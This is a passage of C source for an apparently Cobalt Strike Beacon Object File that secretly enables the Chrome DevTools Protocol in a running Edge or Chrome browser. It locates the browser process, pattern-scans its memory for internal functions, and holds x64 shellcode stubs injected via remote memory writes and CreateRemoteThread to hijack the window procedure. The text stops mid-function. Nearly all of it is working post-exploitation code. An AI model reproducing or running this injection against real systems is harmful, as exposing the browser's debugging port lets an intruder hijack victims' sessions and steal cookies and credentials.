/*
 * CDP-Enabler-BOF
 *
 * Self-resolving BOF that enables CDP in a running Edge or Chrome instance
 * without relying on hardcoded RVAs. Installs a temporary remote WndProc 
 * so StartRemoteDebuggingServer runs on the browser UI thread.
 *
 * Arguments:
 *   <browser> <port>
 *     browser = "edge" or "chrome"
 *     port    = integer 9000-65535
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdarg.h>

#include "beacon.h"

/* MinGW may lower aggregate initialization to a plain memcpy call even in a
 * freestanding BOF. Keep the helper in the object so no CRT import is needed. */
void* memcpy(void* dst, const void* src, size_t len) {
    volatile unsigned char* d = (volatile unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    for (size_t i = 0; i < len; ++i) d[i] = s[i];
    return dst;
}

WINBASEAPI HANDLE  WINAPI KERNEL32$CreateToolhelp32Snapshot(DWORD, DWORD);
WINBASEAPI BOOL    WINAPI KERNEL32$Process32FirstW(HANDLE, LPPROCESSENTRY32W);
WINBASEAPI BOOL    WINAPI KERNEL32$Process32NextW(HANDLE, LPPROCESSENTRY32W);
WINBASEAPI BOOL    WINAPI KERNEL32$Module32FirstW(HANDLE, LPMODULEENTRY32W);
WINBASEAPI BOOL    WINAPI KERNEL32$Module32NextW(HANDLE, LPMODULEENTRY32W);
WINBASEAPI HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
WINBASEAPI BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
WINBASEAPI LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
WINBASEAPI BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
WINBASEAPI BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
WINBASEAPI BOOL    WINAPI KERNEL32$ReadProcessMemory(HANDLE, LPCVOID, LPVOID, SIZE_T, SIZE_T*);
WINBASEAPI HANDLE  WINAPI KERNEL32$CreateRemoteThread(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
WINBASEAPI DWORD   WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
WINBASEAPI BOOL    WINAPI KERNEL32$GetExitCodeThread(HANDLE, LPDWORD);
WINBASEAPI DWORD   WINAPI KERNEL32$GetLastError(void);
WINBASEAPI HANDLE  WINAPI KERNEL32$GetProcessHeap(void);
WINBASEAPI LPVOID  WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
WINBASEAPI BOOL    WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);
WINBASEAPI HMODULE WINAPI KERNEL32$GetModuleHandleW(LPCWSTR);
WINBASEAPI HMODULE WINAPI KERNEL32$LoadLibraryW(LPCWSTR);
WINBASEAPI FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);

WINUSERAPI HWND    WINAPI USER32$FindWindowA(LPCSTR, LPCSTR);
WINUSERAPI HWND    WINAPI USER32$FindWindowExA(HWND, HWND, LPCSTR, LPCSTR);
WINUSERAPI DWORD   WINAPI USER32$GetWindowThreadProcessId(HWND, LPDWORD);
WINUSERAPI HWND    WINAPI USER32$GetParent(HWND);
WINUSERAPI BOOL    WINAPI USER32$IsWindowVisible(HWND);
WINUSERAPI LRESULT WINAPI USER32$SendMessageA(HWND, UINT, WPARAM, LPARAM);

WINBASEAPI int     __cdecl MSVCRT$_wcsicmp(const wchar_t*, const wchar_t*);
WINBASEAPI int     __cdecl MSVCRT$vsnprintf(char*, size_t, const char*, va_list);

#define CreateToolhelp32Snapshot KERNEL32$CreateToolhelp32Snapshot
#define Process32FirstW          KERNEL32$Process32FirstW
#define Process32NextW           KERNEL32$Process32NextW
#define Module32FirstW           KERNEL32$Module32FirstW
#define Module32NextW            KERNEL32$Module32NextW
#define OpenProcess              KERNEL32$OpenProcess
#define CloseHandle              KERNEL32$CloseHandle
#define VirtualAllocEx           KERNEL32$VirtualAllocEx
#define VirtualFreeEx            KERNEL32$VirtualFreeEx
#define WriteProcessMemory       KERNEL32$WriteProcessMemory
#define ReadProcessMemory        KERNEL32$ReadProcessMemory
#define CreateRemoteThread       KERNEL32$CreateRemoteThread
#define WaitForSingleObject      KERNEL32$WaitForSingleObject
#define GetExitCodeThread        KERNEL32$GetExitCodeThread
#define GetLastError             KERNEL32$GetLastError
#define GetProcessHeap           KERNEL32$GetProcessHeap
#define HeapAlloc                KERNEL32$HeapAlloc
#define HeapFree                 KERNEL32$HeapFree
#define GetModuleHandleW         KERNEL32$GetModuleHandleW
#define LoadLibraryW             KERNEL32$LoadLibraryW
#define GetProcAddress           KERNEL32$GetProcAddress
#define GetSystemInfo            KERNEL32$GetSystemInfo
#define FindWindowA              USER32$FindWindowA
#define FindWindowExA            USER32$FindWindowExA
#define GetWindowThreadProcessId USER32$GetWindowThreadProcessId
#define GetParent                USER32$GetParent
#define IsWindowVisible          USER32$IsWindowVisible
#define SendMessageA             USER32$SendMessageA
#define lstrcmpiW                MSVCRT$_wcsicmp

#define WM_START_CDP_REMOTE (WM_USER + 0x2451)
#define INTERNAL_PRINTF_BUFSIZE 8192

static char* internal_output __attribute__((section(".data"))) = NULL;
static DWORD internal_output_size __attribute__((section(".data"))) = 0;

static BOOL bofstart(void) {
    internal_output = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                       INTERNAL_PRINTF_BUFSIZE);
    internal_output_size = 0;
    return internal_output != NULL;
}

static void printoutput(BOOL done) {
    DWORD i;
    if (internal_output && internal_output_size) {
        BeaconOutput(CALLBACK_OUTPUT_UTF8, internal_output, (int)internal_output_size);
        internal_output_size = 0;
        for (i = 0; i < INTERNAL_PRINTF_BUFSIZE; i++) internal_output[i] = 0;
    }
    if (done && internal_output) {
        HeapFree(GetProcessHeap(), 0, internal_output);
        internal_output = NULL;
    }
}

static void internal_printf(const char* format, ...) {
    va_list args;
    int needed;
    char* formatted;
    SIZE_T offset = 0;
    SIZE_T i;

    if (!internal_output || !format) return;
    va_start(args, format);
    needed = MSVCRT$vsnprintf(NULL, 0, format, args);
    va_end(args);
    if (needed <= 0) return;

    formatted = (char*)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)needed + 1);
    if (!formatted) return;
    va_start(args, format);
    MSVCRT$vsnprintf(formatted, (SIZE_T)needed + 1, format, args);
    va_end(args);

    while (offset < (SIZE_T)needed) {
        SIZE_T available = INTERNAL_PRINTF_BUFSIZE - internal_output_size;
        SIZE_T remaining = (SIZE_T)needed - offset;
        SIZE_T transfer = remaining < available ? remaining : available;
        for (i = 0; i < transfer; i++)
            internal_output[internal_output_size + i] = formatted[offset + i];
        internal_output_size += (DWORD)transfer;
        offset += transfer;
        if (internal_output_size == INTERNAL_PRINTF_BUFSIZE) printoutput(FALSE);
    }
    HeapFree(GetProcessHeap(), 0, formatted);
}

#define BeaconPrintf(type, format, ...) internal_printf(format "\n", ##__VA_ARGS__)
#define BOF_RETURN() do { printoutput(TRUE); return; } while (0)

typedef struct {
    UINT64 hwnd;
    UINT64 new_wndproc;
    UINT64 set_window_long_ptr_a;
    UINT64 old_wndproc;
} INSTALL_CTX;

typedef struct {
    UINT64 old_wndproc;
    UINT64 set_window_long_ptr_a;
    UINT64 start_remote_debugging_server;
    UINT64 chrome_new;
    UINT64 factory_vtable;
    UINT32 port;
    UINT32 mode;
} WNDPROC_CTX;

typedef struct {
    const char* browser_name;
    const wchar_t* process_name;
    const wchar_t* module_name_w;
    const uint8_t* start_sig;
    const uint8_t* start_mask;
    size_t start_sig_len;
    const uint8_t* entry1_sig;
    const uint8_t* entry1_mask;
    size_t entry1_sig_len;
    const uint8_t* entry1_alt_sig;
    const uint8_t* entry1_alt_mask;
    size_t entry1_alt_sig_len;
} TARGET_CFG;

static const unsigned char INSTALL_STUB[] = {
    0x53,
    0x48, 0x83, 0xEC, 0x20,
    0x48, 0x89, 0xCB,
    0x48, 0x8B, 0x0B,
    0x48, 0xC7, 0xC2, 0xFC, 0xFF, 0xFF, 0xFF,
    0x4C, 0x8B, 0x43, 0x08,
    0x48, 0x8B, 0x43, 0x10,
    0xFF, 0xD0,
    0x48, 0x89, 0x43, 0x18,
    0x31, 0xC0,
    0x48, 0x83, 0xC4, 0x20,
    0x5B,
    0xC3
};

static const unsigned char WNDPROC_STUB_TEMPLATE[] = {
    0x53,
    0x48, 0x83, 0xEC, 0x70,
    0x48, 0xBB,
    0,0,0,0,0,0,0,0,
    0x48, 0xC7, 0xC2, 0xFC, 0xFF, 0xFF, 0xFF,
    0x4C, 0x8B, 0x03,
    0x48, 0x8B, 0x43, 0x08,
    0xFF, 0xD0,
    0x48, 0xC7, 0xC1, 0x10, 0x00, 0x00, 0x00,
    0x48, 0x8B, 0x43, 0x18,
    0xFF, 0xD0,
    0x48, 0x89, 0x44, 0x24, 0x20,
    0x31, 0xC9,
    0x48, 0x89, 0x48, 0x08,
    0x48, 0x8B, 0x4B, 0x20,
    0x48, 0x89, 0x08,
    0x66, 0x8B, 0x4B, 0x28,
    0x66, 0x89, 0x48, 0x08,
    0x31, 0xC9,
    0x48, 0x89, 0x4C, 0x24, 0x28,
    0x48, 0x89, 0x4C, 0x24, 0x30,
    0x48, 0x89, 0x4C, 0x24, 0x38,
    0x48, 0x89, 0x4C, 0x24, 0x40,
    0x48, 0x89, 0x4C, 0x24, 0x48,
    0x48, 0x89, 0x4C, 0x24, 0x50,
    0x48, 0x8D, 0x4C, 0x24, 0x20,
    0x48, 0x8D, 0x54, 0x24, 0x28,
    0x4C, 0x8D, 0x44, 0x24, 0x40,
    0x44, 0x8B, 0x4B, 0x2C,
    0x48, 0x8B, 0x43, 0x10,
    0xFF, 0xD0,
    0x31, 0xC0,
    0x48, 0x83, 0xC4, 0x70,
    0x5B,
    0xC3
};

static const uint8_t EDGE_START_SIG[] = {
    0x41, 0x57, 0x41, 0x56, 0x41, 0x54, 0x56, 0x57,
    0x55, 0x53, 0x48, 0x83, 0xEC, 0x50,
    0x44, 0x89, 0xCD, 0x4C, 0x89, 0xC3,
    0x48, 0x89, 0xD7, 0x48, 0x89, 0xCE,
    0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x31, 0xE0, 0x48, 0x89, 0x44, 0x24, 0x48,
    0xE8, 0x00, 0x00, 0x00, 0x00,
    0x4C, 0x8B, 0x70, 0x08, 0x4D, 0x85, 0xF6, 0x0F, 0x84,
    0x00, 0x00, 0x00, 0x00,
    0xB9, 0x90, 0x00, 0x00, 0x00
};

static const uint8_t EDGE_START_MASK[] = {
    1,1,1,1,1,1,1,1,
    1,1,1,1,1,1,
    1,1,1,1,1,1,
    1,1,1,1,1,1,
    1,1,1,0,0,0,0,
    1,1,1,1,1,1,1,1,
    1,0,0,0,0,
    1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,1
};

/* Edge 159.0.4402.55: the internal server allocation grew to 0xA8.
 * Keep the older signature intact; both patterns must resolve uniquely. */
static const uint8_t EDGE_159_START_SIG[] = {
    0x41, 0x57, 0x41, 0x56, 0x41, 0x54, 0x56, 0x57,
    0x55, 0x53, 0x48, 0x83, 0xEC, 0x50,
    0x44, 0x89, 0xCD, 0x4C, 0x89, 0xC3,
    0x48, 0x89, 0xD7, 0x48, 0x89, 0xCE,
    0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x31, 0xE0, 0x48, 0x89, 0x44, 0x24, 0x48,
    0xE8, 0x00, 0x00, 0x00, 0x00,
    0x4C, 0x8B, 0x70, 0x08, 0x4D, 0x85, 0xF6, 0x0F, 0x84,
    0x00, 0x00, 0x00, 0x00,
    0xB9, 0xA8, 0x00, 0x00, 0x00
};
_Static_assert(sizeof(EDGE_159_START_SIG) == sizeof(EDGE_START_MASK),
               "Edge 159 start signature/mask length mismatch");

static const uint8_t CHROME_START_SIG[] = {
    0x41, 0x57, 0x41, 0x56, 0x56, 0x57, 0x55, 0x53,
    0x48, 0x83, 0xEC, 0x48,
    0x44, 0x89, 0xCD, 0x4D, 0x89, 0xC6,
    0x48, 0x89, 0xD3, 0x48, 0x89, 0xCE,
    0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x31, 0xE0, 0x48, 0x89, 0x44, 0x24, 0x40, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x4C, 0x8B, 0x78, 0x08, 0x4D, 0x85, 0xFF, 0x0F, 0x84,
    0xE8, 0x00, 0x00, 0x00,
    0xB9, 0x90, 0x00, 0x00, 0x00
};

static const uint8_t CHROME_START_MASK[] = {
    1,1,1,1,1,1,1,1,
    1,1,1,1,
    1,1,1,1,1,1,
    1,1,1,1,1,1,
    1,1,1,0,0,0,0,
    1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,1,1,1,1,1,
    1,1,1,1,
    1,1,1,1,1
};

/* Edge/Chrome 147 operator new signature. */
static const uint8_t OPERATOR_NEW_SIG_V147[] = {
    0x40, 0x53, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x8B, 0xD9, 0xEB
};
static const uint8_t OPERATOR_NEW_MASK_V147[] = {
    1,1,1,1,1,1,1,1,1,1
};

/* Edge 154 switched to a direct malloc call at the start of operator new. */
static const uint8_t EDGE_154_OPERATOR_NEW_SIG[] = {
    0x40, 0x53, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x8B, 0xD9, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x48, 0x85, 0xC0, 0x75, 0x00,
    0x48, 0x8B, 0xCB, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x85, 0xC0, 0x74, 0x00,
    0x48, 0x8B, 0xCB
};
static const uint8_t EDGE_154_OPERATOR_NEW_MASK[] = {
    1,1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,0,
    1,1,1,1,
    0,0,0,0,
    1,1,1,0,
    1,1,1
};

/* Kept separate from Edge so later Chromium build changes can diverge. */
static const uint8_t CHROME_154_OPERATOR_NEW_SIG[] = {
    0x40, 0x53, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x8B, 0xD9, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x48, 0x85, 0xC0, 0x75, 0x00,
    0x48, 0x8B, 0xCB, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x85, 0xC0, 0x74, 0x00,
    0x48, 0x8B, 0xCB
};
static const uint8_t CHROME_154_OPERATOR_NEW_MASK[] = {
    1,1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,0,
    1,1,1,1,
    0,0,0,0,
    1,1,1,0,
    1,1,1
};

/* Edge/Chrome 158 operator new signature. Relative call targets are masked. */
static const uint8_t OPERATOR_NEW_SIG_V158[] = {
    0x40, 0x53, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x8B, 0xD9, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x48, 0x85, 0xC0, 0x75, 0x19, 0x48, 0x8B, 0xCB, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x85, 0xC0, 0x74, 0x13, 0x48, 0x8B, 0xCB, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x48, 0x85, 0xC0, 0x74, 0xE7, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0xC3
};
static const uint8_t OPERATOR_NEW_MASK_V158[] = {
    1,1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,1,1,1,1,
    0,0,0,0,
    1,1,1,1,1,1,1,1,1,1,1,1
};

static const uint8_t VTABLE_ENTRY0_SIG_V147[] = {
    0x56, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x89, 0xCE,
    0xF6, 0xC2, 0x01, 0x74, 0x08, 0x48, 0x89, 0xF1,
    0xE8, 0x00, 0x00, 0x00, 0x00, 0x48, 0x89, 0xF0,
    0x48, 0x83, 0xC4, 0x20, 0x5E, 0xC3
};
static const uint8_t VTABLE_ENTRY0_MASK_V147[] = {
    1,1,1,1,1,1,1,1,
    1,1,1,1,1,1,1,1,
    1,0,0,0,0,1,1,1,
    1,1,1,1,1,1
};

/* Edge/Chrome 158 TCPServerSocketFactory deleting destructor. */
static const uint8_t VTABLE_ENTRY0_SIG_V158[] = {
    0x56, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x89, 0xCE,
    0xF6, 0xC2, 0x01, 0x74, 0x0D,
    0xBA, 0x10, 0x00, 0x00, 0x00,
    0x48, 0x89, 0xF1, 0xE8,
    0x00, 0x00, 0x00, 0x00,
    0x48, 0x89, 0xF0, 0x48, 0x83, 0xC4, 0x20, 0x5E, 0xC3
};
static const uint8_t VTABLE_ENTRY0_MASK_V158[] = {
    1,1,1,1,1,1,1,1,
    1,1,1,1,1,
    1,1,1,1,1,
    1,1,1,1,
    0,0,0,0,
    1,1,1,1,1,1,1,1,1
};

/* Edge and Chrome each get their known-unique CreateForHttpServer signature. */
static const uint8_t EDGE_ENTRY1_SIG[] = {
    0x48, 0x89, 0xD0, 0x0F, 0xB7, 0x51, 0x08, 0x48
};

static const uint8_t CHROME_ENTRY1_SIG[] = {
    0x41, 0x57, 0x41, 0x56, 0x56, 0x57, 0x55, 0x53,
    0x48, 0x81, 0xEC, 0x88, 0x00, 0x00, 0x00,
    0x48, 0x89, 0xD6, 0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x31, 0xE0, 0x48, 0x89, 0x84, 0x24, 0x80, 0x00, 0x00, 0x00,
    0x0F, 0xB7, 0x59, 0x08, 0xB9, 0x38, 0x00, 0x00, 0x00,
    0xE8, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x89, 0xC7, 0x48, 0x8B, 0x05, 0x00, 0x00, 0x00, 0x00,
    0x48, 0x8D, 0x0D, 0x00, 0x00, 0x00, 0x00
};

static const uint8_t CHROME_ENTRY1_MASK[] = {
    1,1,1,1,1,1,1,1,
    1,1,1,1,1,1,1,
    1,1,1,1,1,1,0,0,0,0,
    1,1,1,1,1,1,1,1,1,1,1,
    1,1,1,1,1,1,1,1,1,
    1,0,0,0,0,
    1,1,1,1,1,1,0,0,0,0,
    1,1,1,0,0,0,0
};

static void bof_memset(void* dst, int c, SIZE_T len) {
    SIZE_T i;
    volatile unsigned char* d = (unsigned char*)dst;
    for (i = 0; i < len; i++) d[i] = (unsigned char)c;
}

static void PatchQword(unsigned char* buf, SIZE_T off, UINT64 value) {
    memcpy(buf + off, &value, sizeof(value));
}

static int ascii_equals_literal(const char* s, int len, const char* lit) {
    int i = 0;
    if (!s || !lit) return 0;
    while (i < len && s[i] && lit[i]) {
        if (s[i] != lit[i]) return 0;
        i++;
    }
    if (lit[i] != 0) return 0;
    if (i < len && s[i] != 0) return 0;
    return 1;
}

static BOOL IsBrowserProcess(DWORD pid) {
    HWND hwnd = FindWindowA("Chrome_WidgetWin_1", NULL);
    while (hwnd) {
        DWORD window_pid = 0;
        GetWindowThreadProcessId(hwnd, &window_pid);
        if (window_pid == pid && GetParent(hwnd) == NULL && IsWindowVisible(hwnd)) {
            return TRUE;
        }
        hwnd = FindWindowExA(NULL, hwnd, "Chrome_WidgetWin_1", NULL);
    }
    return FALSE;
}

static DWORD FindBrowserProcess(const wchar_t* target_proc_name) {
    HANDLE hSnapshot;
    PROCESSENTRY32W pe;
    DWORD browser_pid = 0;

    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;

    bof_memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(hSnapshot, &pe)) {
        do {
            if (lstrcmpiW(pe.szExeFile, target_proc_name) == 0) {
                if (IsBrowserProcess(pe.th32ProcessID)) {
                    browser_pid = pe.th32ProcessID;
                    break;
                }
            }
        } while (Process32NextW(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
    return browser_pid;
}

static HWND FindBrowserWindowForPid(DWORD pid) {
    HWND hwnd = FindWindowA("Chrome_WidgetWin_1", NULL);
    while (hwnd) {
        DWORD window_pid = 0;
        GetWindowThreadProcessId(hwnd, &window_pid);
        if (window_pid == pid && GetParent(hwnd) == NULL && IsWindowVisible(hwnd)) {
            return hwnd;
        }
        hwnd = FindWindowExA(NULL, hwnd, "Chrome_WidgetWin_1", NULL);
    }
    return NULL;
}

static BOOL GetRemoteModule(DWORD pid, const wchar_t* module_name, uintptr_t* base_out, DWORD* size_out) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    MODULEENTRY32W me;
    BOOL ok = FALSE;

    if (snap == INVALID_HANDLE_VALUE) return FALSE;
    bof_memset(&me, 0, sizeof(me));
    me.dwSize = sizeof(me);
    if (Module32FirstW(snap, &me)) {
        do {
            if (lstrcmpiW(me.szModule, module_name) == 0) {
                *base_out = (uintptr_t)me.modBaseAddr;
                *size_out = me.modBaseSize;
                ok = TRUE;
                break;
            }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return ok;
}

static BOOL GetRemoteSystemProc(DWORD pid, const wchar_t* module_name, const char* proc_name, uintptr_t* out_addr) {
    HMODULE local_mod = GetModuleHandleW(module_name);
    FARPROC local_proc;
    uintptr_t local_rva;
    uintptr_t remote_base;
    DWORD remote_size;

    if (!local_mod) local_mod = LoadLibraryW(module_name);
    if (!local_mod) return FALSE;
    local_proc = GetProcAddress(local_mod, proc_name);
    if (!local_proc) return FALSE;
    local_rva = (uintptr_t)local_proc - (uintptr_t)local_mod;
    if (!GetRemoteModule(pid, module_name, &remote_base, &remote_size)) return FALSE;
    *out_addr = remote_base + local_rva;
    return TRUE;
}

static BOOL GetRemoteSectionInfo(HANDLE hProcess, uint8_t* module_base,
                                 uint8_t** text_base, SIZE_T* text_size,
                                 uint8_t** rdata_base, SIZE_T* rdata_size) {
    IMAGE_DOS_HEADER dos;
    IMAGE_NT_HEADERS64 nt;
    IMAGE_SECTION_HEADER section;
    SIZE_T read = 0;
    DWORD i;
    uint8_t* section_hdr;

    if (!ReadProcessMemory(hProcess, module_base, &dos, sizeof(dos), &read) || read != sizeof(dos))
        return FALSE;
    if (dos.e_magic != IMAGE_DOS_SIGNATURE)
        return FALSE;

    if (!ReadProcessMemory(hProcess, module_base + dos.e_lfanew, &nt, sizeof(nt), &read) || read != sizeof(nt))
        return FALSE;
    if (nt.Signature != IMAGE_NT_SIGNATURE)
        return FALSE;

    section_hdr = module_base + dos.e_lfanew + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    *text_base = NULL;
    *rdata_base = NULL;

    for (i = 0; i < nt.FileHeader.NumberOfSections; i++) {
        if (!ReadProcessMemory(hProcess, section_hdr + (i * sizeof(IMAGE_SECTION_HEADER)),
                               &section, sizeof(section), &read) || read != sizeof(section))
            continue;

        if (section.Name[0] == '.' && section.Name[1] == 't' && section.Name[2] == 'e' &&
            section.Name[3] == 'x' && section.Name[4] == 't') {
            *text_base = module_base + section.VirtualAddress;
            *text_size = section.Misc.VirtualSize;
        } else if (section.Name[0] == '.' && section.Name[1] == 'r' && section.Name[2] == 'd' &&
                   section.Name[3] == 'a' && section.Name[4] == 't' && section.Name[5] == 'a') {
            *rdata_base = module_base + section.VirtualAddress;
            *rdata_size = section.Misc.VirtualSize;
        }
    }

    return (*text_base != NULL && *rdata_base != NULL);
}

static int CountRemoteSignatureHits(HANDLE hProcess, uint8_t* start, SIZE_T size,
                                    const uint8_t* sig, const uint8_t* mask, SIZE_T sig_len,
                                    uintptr_t* first_hit) {
    const SIZE_T chunk = 0x10000;
    SIZE_T offset = 0;
    int count = 0;
    uint8_t* buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, chunk + sig_len);
    if (!buf) return 0;

    if (first_hit) *first_hit = 0;

    while (offset < size) {
        SIZE_T to_read = size - offset;
        SIZE_T read = 0, end, i;
        if (to_read > chunk + sig_len - 1) to_read = chunk + sig_len - 1;

        if (!ReadProcessMemory(hProcess, start + offset, buf, to_read, &read) || read < sig_len) {
            offset += chunk;
            continue;
        }

        end = read - sig_len;
        for (i = 0; i <= end; i++) {
            BOOL match = TRUE;
            SIZE_T j;
            for (j = 0; j < sig_len && match; j++) {
                if (!mask || mask[j]) {
                    if (buf[i + j] != sig[j]) match = FALSE;
                }
            }
            if (match) {
                if (count == 0 && first_hit) {
                    *first_hit = (uintptr_t)(start + offset + i);
                }
                count++;
            }
        }
        offset += chunk;
    }

    HeapFree(GetProcessHeap(), 0, buf);
    return count;
}

static void* ResolveUniqueRemoteSignature(HANDLE hProcess, uint8_t* start, SIZE_T size,
                                          const uint8_t* primary_sig,
                                          const uint8_t* primary_mask,
                                          SIZE_T primary_len,
                                          const uint8_t* fallback_sig,
                                          const uint8_t* fallback_mask,
                                          SIZE_T fallback_len) {
    uintptr_t candidate = 0;
    int hits = CountRemoteSignatureHits(hProcess, start, size, primary_sig,
                                        primary_mask, primary_len, &candidate);
    if (hits == 1 && candidate) return (void*)candidate;

    if (fallback_sig && fallback_len) {
        candidate = 0;
        hits = CountRemoteSignatureHits(hProcess, start, size, fallback_sig,
                                        fallback_mask, fallback_len, &candidate);
        if (hits == 1 && candidate) return (void*)candidate;
    }
    return NULL;
}

static void* ResolveCallAfterMovEcxImmediate(HANDLE hProcess, uintptr_t function_start,
                                             uint32_t immediate, uint8_t* text_base,
                                             SIZE_T text_size) {
    uint8_t code[0x200];
    SIZE_T read = 0;
    uintptr_t candidate = 0;
    int hits = 0;
    SIZE_T i;

    if (!ReadProcessMemory(hProcess, (LPCVOID)function_start, code, sizeof(code), &read) ||
        read < 10) {
        BeaconPrintf(CALLBACK_ERROR,
                     "[-] allocator call scan could not read start routine: %lu",
                     (unsigned long)GetLastError());
        return NULL;
    }

    for (i = 0; i + 10 <= read; i++) {
        uint32_t value;
        int32_t displacement;
        uintptr_t target;
        if (code[i] != 0xB9 || code[i + 5] != 0xE8) continue;
        memcpy(&value, code + i + 1, sizeof(value));
        if (value != immediate) continue;
        memcpy(&displacement, code + i + 6, sizeof(displacement));
        target = function_start + i + 10 + displacement;
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] allocator call candidate +0x%lX -> 0x%p",
                     (unsigned long)i, (void*)target);
        if (target < (uintptr_t)text_base ||
            target >= (uintptr_t)(text_base + text_size)) continue;
        candidate = target;
        hits++;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] valid allocator call candidates: %d", hits);
    return hits == 1 ? (void*)candidate : NULL;
}

static int ScanRemoteForAllSignatures(HANDLE hProcess, uint8_t* start, SIZE_T size,
                                      const uint8_t* sig, const uint8_t* mask, SIZE_T sig_len,
                                      uint64_t* out_matches, int max_matches) {
    const SIZE_T chunk = 0x10000;
    SIZE_T offset = 0;
    int count = 0;
    uint8_t* buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, chunk + sig_len);
    if (!buf) return 0;

    while (offset < size && count <= max_matches) {
        SIZE_T to_read = size - offset;
        SIZE_T read = 0, end, i;
        if (to_read > chunk + sig_len - 1) to_read = chunk + sig_len - 1;

        if (!ReadProcessMemory(hProcess, start + offset, buf, to_read, &read) || read < sig_len) {
            offset += chunk;
            continue;
        }

        end = read - sig_len;
        for (i = 0; i <= end && count <= max_matches; i++) {
            BOOL match = TRUE;
            SIZE_T j;
            for (j = 0; j < sig_len && match; j++) {
                if (!mask || mask[j]) {
                    if (buf[i + j] != sig[j]) match = FALSE;
                }
            }
            if (match) {
                if (count < max_matches) {
                    out_matches[count] = (uint64_t)(uintptr_t)(start + offset + i);
                }
                count++;
            }
        }
        offset += chunk;
    }

    HeapFree(GetProcessHeap(), 0, buf);
    return count;
}

static void* FindVtableInRdata(HANDLE hProcess, uint8_t* rdata_base, SIZE_T rdata_size,
                               uint64_t* destr_addrs, int destr_count, uint64_t entry1_addr,
                               uint8_t* text_base, SIZE_T text_size) {
    const SIZE_T chunk = 0x10000;
    SIZE_T offset = 0;
    int hits = 0;
    void* candidate = NULL;
    uint8_t* buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, chunk + 8);
    if (!buf) return NULL;

    while (offset < rdata_size && hits <= 1) {
        SIZE_T to_read = rdata_size - offset;
        SIZE_T read = 0, end, i;
        if (to_read > chunk + 8) to_read = chunk + 8;

        if (!ReadProcessMemory(hProcess, rdata_base + offset, buf, to_read, &read) || read < 16) {
            offset += chunk;
            continue;
        }

        end = (read >= 16) ? (read - 16) : 0;
        for (i = 0; i <= end; i += 8) {
            uint64_t first = *(uint64_t*)(buf + i);
            uint64_t second = *(uint64_t*)(buf + i + 8);
            BOOL valid_entry0 = FALSE;
            if (second != entry1_addr) continue;
            if (destr_count > 0) {
                int di;
                for (di = 0; di < destr_count; di++) {
                    if (first == destr_addrs[di]) {
                        valid_entry0 = TRUE;
                        break;
                    }
                }
            }
            else if (first >= (uint64_t)text_base &&
                     first < (uint64_t)(text_base + text_size)) {
                valid_entry0 = TRUE;
            }
            if (valid_entry0) {
                hits++;
                candidate = rdata_base + offset + i;
                if (hits > 1) break;
            }
        }
        offset += chunk;
    }

    HeapFree(GetProcessHeap(), 0, buf);
    return hits == 1 ? candidate : NULL;
}

static BOOL ResolveSymbolsRuntime(HANDLE hProcess, uintptr_t module_base, const TARGET_CFG* target,
                                  uintptr_t* start_server, uintptr_t* chrome_new, uintptr_t* factory_vtable) {
    uint8_t* text_base = NULL;
    uint8_t* rdata_base = NULL;
